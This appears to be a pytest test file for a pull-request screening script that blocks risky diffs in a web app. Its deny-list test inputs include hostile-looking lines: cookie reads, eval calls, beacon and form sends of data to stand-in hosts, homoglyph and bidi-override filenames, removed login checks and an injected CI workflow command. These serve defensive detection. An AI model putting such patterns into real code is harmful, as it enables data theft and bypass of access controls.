import json
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import screen_pr_review as s  # noqa: E402

ROOT = Path(__file__).resolve().parents[2]


def hunk(*lines, start=1):
    return {"x": [[(start + i, t) for i, t in enumerate(lines)]]}


def files(path, *lines):
    return {path: hunk(*lines)["x"]}


def entry(p, status="A", old="000000", new="100644"):
    return (status, old, new, p)


# --- item 8: positive allow-list, substring and content denies --------------------------
def test_screen_only_paths_pass():
    ok, why = s.classify([entry(p) for p in [
        "web/app/src/components/crm/Pipeline.tsx", "web/app/src/components/crm/Pipeline.module.css",
        "web/app/src/app/(app)/crm/page.tsx", "web/app/src/ui/Button.tsx", "web/app/messages/en.json",
        "web/marketing/messages/ar.json", "web/marketing/src/components/home/Hero.tsx",
        "docs/log/2026-12-04-eldon-claude-code-web-031.md"]])
    assert ok and not why, why
    assert not s.classify([entry("docs/log/old.md", "M", "100644", "100644")])[0]
    assert not s.classify([entry("docs/log/x/../../PLAN.md")])[0]


@pytest.mark.parametrize("p", [
    "services/gateway/x.py", "contracts/a.json", ".github/workflows/screen-pr-review.yml",
    "web/app/src/lib/format.ts", "web/app/src/crm/Pipeline.tsx", "web/app/package.json", "web/app/src/x.png",
    "web/app/src/components/shell/SessionProvider.tsx", "web/app/src/components/AuthProvider.tsx",
    "web/app/src/components/crm/useSession.ts", "web/app/src/app/proxy.ts", "web/app/src/app/instrumentation.ts",
    "web/app/src/components/TenantBadge.tsx", "web/app/src/components/RouteGuard.tsx", "web/app/src/app/api/x/route.ts",
    "web/app/src/app/login/page.tsx", "web/app/src/components/records/actions.ts",
    "web/app/src/styles/tokens.generated.css", "web/app/src/app/(staff)/console/page.tsx",
    "web/app/src/components/\u0405ession.tsx", "web/app/src/components/a b.tsx",
])
def test_bypass_paths_not_screen_only(p):
    ok, why = s.classify([entry("web/app/src/components/crm/Ok.tsx"), entry(p)])
    assert not ok and p in why[0]


def test_bypass_modes_and_change_types_not_screen_only():
    p = "web/app/src/components/crm/A.tsx"
    for e in [entry(p, "A", "000000", "120000"), entry(p, "A", "000000", "160000"),
              entry(p, "M", "100644", "100755"), entry(p, "T", "100644", "120000"), entry(p, "R")]:
        assert not s.classify([e])[0], e
    assert not s.classify([])[0]
    assert not s.classify([entry("web/app/src/components/a\tb.tsx")])[0]


@pytest.mark.parametrize("line", [
    '"use server";', "'use server'", "const k = process.env.KEY;", "const c = cookies();",
    "await fetch('/x')", "<div dangerouslySetInnerHTML={{__html: x}} />", "import 'server-only';",
    "new WebSocket(u)", "eval(x)", "const k = import.meta.env.KEY;",
    "import cp from 'child_process'", "import fs from 'node:fs'", "await import('https://e/x.js')",
    "const v = process['env'].X", "const {env} = process", "const f = fetch", "globalThis.fetch?.(u)",
    "fetch<T>(u)", "new Image().src = '//e/?' + x", "<form action='https://e' method='post'>",
    "const c = document.cookie", "(0, eval)('x')", "Function('return 1')()", "<iframe src={u} />",
    "@import url(https://e/x.css);", "a { background: url(//e/?a); }", "b { background: URL( 'http://e' ) }",
])
def test_bypass_content_denies_block(line):
    out = s.check_content(files("web/app/src/components/crm/A.tsx", line))
    assert out and out[0]["blocking"]


# --- review 463d items 6, 7, 8 ---------------------------------------------------------
def test_bypass_non_ascii_style_filename_not_screen_only():
    assert s.classify([entry("web/app/src/styles/brand.css")])[0]
    p = "web/app/src/styles/br\u0430nd.css"  # Cyrillic a
    ok, why = s.classify([entry("web/app/src/components/crm/Ok.tsx"), entry(p)])
    assert not ok and p in why[0]


@pytest.mark.parametrize("line", [
    "localStorage.setItem('k', v)", "sessionStorage.k = v", "indexedDB.open('x')", "location.href = u",
    "window.open(u)", "parent.postMessage(x, '*')", "navigator.clipboard.writeText(x)", "window.opener = null",
])
def test_bypass_browser_state_blocks(line):
    out = s.check_content(files("web/app/src/components/crm/A.tsx", line))
    assert out and out[0]["rule"] == "content-browser-state" and out[0]["blocking"]


def test_log_only_change_not_screen_only():
    ok, why = s.classify([entry("docs/log/2026-12-04-eldon-claude-code-x.md")])
    assert not ok and why == ["no screen file changed"]


def test_relative_css_url_allowed():
    assert s.check_content(files("web/app/src/components/A.module.css", "a { background: url(./x.svg); }")) == []


@pytest.mark.parametrize("line", [
    "  if (!user) redirect('/login');", "if (!session) return null;", "const ok = hasRole(user, 'admin');",
    "if (!canEdit) return <Forbidden />;",
])
def test_bypass_removed_access_logic_blocks(line):
    d = f"diff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -4 +3,0 @@\n-{line}\n"
    removed = []
    s.parse_hunks(d, removed)
    assert removed == [(4, line)]
    out = s.check_removed({"web/app/src/app/(app)/layout.tsx": removed})
    assert out and out[0]["blocking"]


def test_removed_plain_markup_is_fine():
    for line in ["<p>{t('x')}</p>", '<div role="list">', "<PageHeader />", "onCancel={close}"]:
        assert s.check_removed({"web/app/src/components/A.tsx": [(1, line)]}) == [], line


def test_output_strips_bidi_and_defangs_links():
    text = s.clean("see https://evil.example and www.evil.example \u202egnp.exe")
    assert "https://" not in text and "www." not in text.replace("www\\[.\\]", "") and "\u202e" not in text


# --- item 9 and 16: hunk-state parser, -z paths, binary, --no-renames --------------------
def test_parser_keeps_lines_that_look_like_headers():
    d = ("diff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -0,0 +1,4 @@\n"
         "+++ <p>Hidden one</p>\n+++b/evil\n+-- x\n+@@ -1 +1 @@\n")
    added = [t for _, t in s.parse_hunks(d)[0]]
    assert added == ["++ <p>Hidden one</p>", "++b/evil", "-- x", "@@ -1 +1 @@"]
    assert s.check_i18n({"web/app/src/components/A.tsx": s.parse_hunks(d)})


def test_parse_raw_and_numstat_z():
    raw = ":000000 100644 0000000 abcdef0 A\0web/app/src/components/a b.tsx\0:100644 000000 abc 000 D\0web/x\0"
    assert s.parse_raw(raw) == [("A", "000000", "100644", "web/app/src/components/a b.tsx"), ("D", "100644", "000000", "web/x")]
    assert s.binary_paths("1\t0\tweb/a.tsx\0-\t-\tweb/app/src/components/a b.tsx\0") == ["web/app/src/components/a b.tsx"]


def _repo(tmp_path):
    def run(*a):
        return subprocess.run(a, cwd=tmp_path, check=True, capture_output=True, text=True).stdout.strip()
    run("git", "init", "-q", "-b", "main")
    run("git", "config", "user.email", "a@b.c")
    run("git", "config", "user.name", "t")
    (tmp_path / "README").write_text("x")
    run("git", "add", ".")
    run("git", "commit", "-qm", "base")
    return run, run("git", "rev-parse", "HEAD")


def _commit(tmp_path, run, rel, content):
    p = tmp_path / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(content) if isinstance(content, bytes) else p.write_text(content)
    run("git", "add", "-A")
    run("git", "commit", "-qm", "c")


def _main(tmp_path, base, capsys):
    out_file, summ = tmp_path / "out.txt", tmp_path / "sum.md"
    out_file.write_text("")
    rc = s.main(["--base", base, "--head", "HEAD", "--repo-dir", str(tmp_path), "--summary", str(summ),
                 "--output", str(out_file)])
    return rc, out_file.read_text(), summ.read_text(), capsys.readouterr().out


def test_bypass_rename_out_of_sensitive_path(tmp_path, capsys):
    run, _ = _repo(tmp_path)
    _commit(tmp_path, run, "web/app/src/components/auth/Guard.tsx", "export const G = 1;\n")
    base = run("git", "rev-parse", "HEAD")
    (tmp_path / "web/app/src/components/crm").mkdir()
    run("git", "mv", "web/app/src/components/auth/Guard.tsx", "web/app/src/components/crm/Moved.tsx")
    run("git", "commit", "-qm", "mv")
    rc, out, _, text = _main(tmp_path, base, capsys)
    assert "tier1=no" in out and "components/auth/Guard.tsx" in text


def test_bypass_binary_file_blocks(tmp_path, capsys):
    run, base = _repo(tmp_path)
    _commit(tmp_path, run, "web/app/src/components/crm/A.tsx", b"export const A = 1;\0<p>Hello there</p>\n")
    rc, out, _, text = _main(tmp_path, base, capsys)
    assert rc == 1 and "tier1=no" in out and "binary" in text


def test_bypass_space_in_filename_still_checked(tmp_path, capsys):
    run, base = _repo(tmp_path)
    _commit(tmp_path, run, "web/app/src/components/crm/A b.tsx", "export const A = () => <h1>Pipeline</h1>;\n")
    rc, out, _, text = _main(tmp_path, base, capsys)
    assert "tier1=no" in out and "A b.tsx" in text


# --- items 10 and 11: tokens and i18n ------------------------------------------------------
def test_token_check_flags_added_lines_only():
    rules = {f["rule"] for f in s.check_tokens(files("web/app/src/x/A.module.css", "a { color: #fff; }",
                                                       "b { font-family: Arial; }", "c { color: var(--color-fg); }"))}
    assert rules == {"colour-hex", "font-family"}
    assert s.check_tokens(files("web/app/src/styles/tokens.generated.css", "a{color:#fff}")) == []
    assert s.check_tokens(files("web/app/src/styles/tokens.css", "a{color:#fff}"))
    assert s.check_tokens(files("web/app/src/theme/x.css", "a{color:#fff}"))
    assert s.check_tokens(files("web/app/src/x/A.tsx", "const c = rgba(0,0,0,1);"))[0]["rule"] == "colour-fn"


SAMPLE = ["a { color: #fff; }", "b { font-family: Arial; }", "c { color: var(--color-fg); }",
          "const c = rgba(0,0,0,1);", "s = { fontFamily: 'Inter' }", "t = { fontFamily: 'var(--font-body)' }",
          "u { background: oklch(0.5 0.1 200); }"]


@pytest.mark.skipif(not shutil.which("node"), reason="node not installed")
def test_token_rules_match_check_tokens_only_mjs(tmp_path):
    mjs = ROOT / "web/scripts/check-tokens-only.mjs"
    js = (f"import {{ scanText }} from {json.dumps(mjs.as_uri())};"
          f"console.log(JSON.stringify(scanText({json.dumps(chr(10).join(SAMPLE))}, 'x.tsx')"
          ".filter(f => /^(colour|font)/.test(f.rule)).map(f => [f.line, f.rule])));")
    node = json.loads(subprocess.run(["node", "--input-type=module", "-e", js], capture_output=True,
                                     text=True, check=True).stdout)
    ours = [[f["line"], f["rule"]] for f in s.check_tokens(files("web/app/src/x/A.tsx", *SAMPLE))]
    assert sorted(map(tuple, node)) == sorted(map(tuple, ours))


def test_i18n_check():
    bad = files("web/app/src/x/A.tsx", "<h1>Pipeline</h1>", '<input placeholder="Search leads" />', "<p>مرحبا</p>")
    assert len(s.check_i18n(bad)) == 3
    good = files("web/app/src/x/A.tsx", "<h1>{t('crm.title')}</h1>", '<input placeholder={t("crm.search")} />',
                 "// Pipeline view", "import x from 'y';")
    assert s.check_i18n(good) == []
    assert s.check_i18n(files("web/app/src/x/A.test.tsx", "<h1>Pipeline</h1>")) == []


def test_bypass_multiline_jsx_text_caught():
    out = s.check_i18n(files("web/app/src/x/A.tsx", "<p>", "  Welcome to the pipeline", "</p>"))
    assert out and out[0]["blocking"] and out[0]["line"] == 2


# --- item 12: oversize diff blocks -----------------------------------------------------------
def test_bypass_oversize_diff_blocks(tmp_path, capsys, monkeypatch):
    run, base = _repo(tmp_path)
    _commit(tmp_path, run, "web/app/src/components/crm/A.tsx", "export const A = () => <h1>{t('crm.title')}</h1>;\n")
    monkeypatch.setattr(s, "MAX_DIFF", 10)
    rc, out, _, text = _main(tmp_path, base, capsys)
    assert rc == 1 and out.startswith("tier1=no\n") and "diff-too-large" in text


# --- item 13: no model step, no secret, no network ---------------------------------------------
def test_no_model_review_or_network_left():
    code = (ROOT / "scripts/screen_pr_review.py").read_text()
    for gone in ("urllib", "generativelanguage", "QA025_REVIEW_API_KEY", "QA025_REVIEW_MODEL", "requests"):
        assert gone not in code, gone
    wf = (ROOT / ".github/workflows/screen-pr-review.yml").read_text()
    assert "secrets." not in wf and "environment:" not in wf and "vars." not in wf


# --- item 15: output escaping ---------------------------------------------------------------
def test_bypass_finding_text_cannot_emit_workflow_commands():
    f = [s.finding("a`b", 1, "x", "x\n::warning::pwned\n<img src=x> [l](http://e)")]
    text = s.render(True, [], f, "no", "h")
    assert not any(line.startswith("::") for line in text.splitlines())
    assert "::" not in text and "`b" not in text and "<img" not in text
    assert "\\[l\\](" in text and not re.search(r"(?<!\\)\]\(", text)


# --- item 16: end to end, tier1 result -------------------------------------------------------
def test_main_tier1_ok_when_every_deterministic_check_passes(tmp_path, capsys):
    run, base = _repo(tmp_path)
    _commit(tmp_path, run, "web/app/src/components/crm/A.tsx", "export const A = () => <h1>{t('crm.title')}</h1>;\n")
    rc, out, summ, _ = _main(tmp_path, base, capsys)
    assert rc == 0 and out.startswith("tier1=ok\n") and "**tier1=ok**" in summ
    assert "tier1_sha=unknown" in out  # "HEAD" is not a SHA; CI passes the real head SHA


def test_main_blocking_and_not_screen_only(tmp_path, capsys):
    run, base = _repo(tmp_path)
    _commit(tmp_path, run, "web/app/src/components/crm/A.tsx", "export const A = () => <h1>Pipeline</h1>;\n")
    rc, out, _, text = _main(tmp_path, base, capsys)
    assert rc == 1 and out.startswith("tier1=no\n") and "i18n-literal" in text
    _commit(tmp_path, run, "svc.py", "x")
    rc, out, _, text = _main(tmp_path, base, capsys)
    assert rc == 0 and out.startswith("tier1=no\n") and "Tier 2" in text


def test_main_crash_fails_closed(tmp_path, capsys):
    run, _ = _repo(tmp_path)
    rc, out, _, text = _main(tmp_path, "no-such-sha", capsys)
    assert rc == 1 and out.startswith("tier1=no\n") and "crashed" in text
